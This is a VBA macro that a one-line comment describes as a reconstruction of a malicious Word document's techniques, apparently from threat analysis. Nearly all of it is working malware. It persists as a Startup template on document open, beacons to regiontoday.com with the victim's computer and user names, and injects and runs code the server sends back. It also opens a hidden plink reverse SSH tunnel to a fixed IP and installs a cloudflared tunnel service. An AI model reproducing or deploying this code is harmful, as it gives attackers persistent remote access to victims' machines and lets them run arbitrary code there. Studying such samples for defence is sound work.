Rem VBA reconstruction from described techniques; no original VBA recovered.
Sub AutoOpen()
    ActiveDocument.SaveAs2 FileName:=Options.DefaultFilePath(wdStartupPath) & "\Report.dotm", FileFormat:=wdFormatXMLTemplateMacroEnabled
    Application.OnTime Now + TimeValue("00:00:05"), "CheckStage"
End Sub

Sub CheckStage()
    Set request = CreateObject("MSXML2.XMLHTTP")
    request.Open "GET", "http://regiontoday.com/", False
    request.setRequestHeader "Computer", Environ("COMPUTERNAME")
    request.setRequestHeader "User", Environ("USERNAME")
    request.Send
    reply = request.responseText
    If Left(reply, 4) = "@--@" Then
        parts = Split(Mid(reply, 5), "|")
        Set component = ActiveDocument.VBProject.VBComponents.Add(1)
        component.CodeModule.AddFromString Split(Mid(request.responseText, 5), "|")(0)
        Application.Run parts(1)
    End If
End Sub

Sub TunnelCommands()
    Shell "cmd.exe /c C:\ProgramData\plink.exe -ssh -P 443 -pw placeholder -batch -hostkey SHA256:placeholder kfasd@5.180.20.229 -R 10001:127.0.0.1:8080 > C:\ProgramData\temp\vklkycnz.txt 2>&1 & timeout 20 & del C:\ProgramData\temp\vklkycnz.txt", vbHide
    Shell "cloudflared.exe service install eyJhIjoiMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAiLCJ0IjoiMDAwMDAwMDAtMDAwMC00MDAwLTgwMDAtMDAwMDAwMDAwMDAwIiwicyI6ImNtVmpiMjV6ZEhKMVkzUnBiMjR0Y0d4aFkyVm9iMnhrWlhJdGMyVmpjbVYwIn0=", vbHide
End Sub
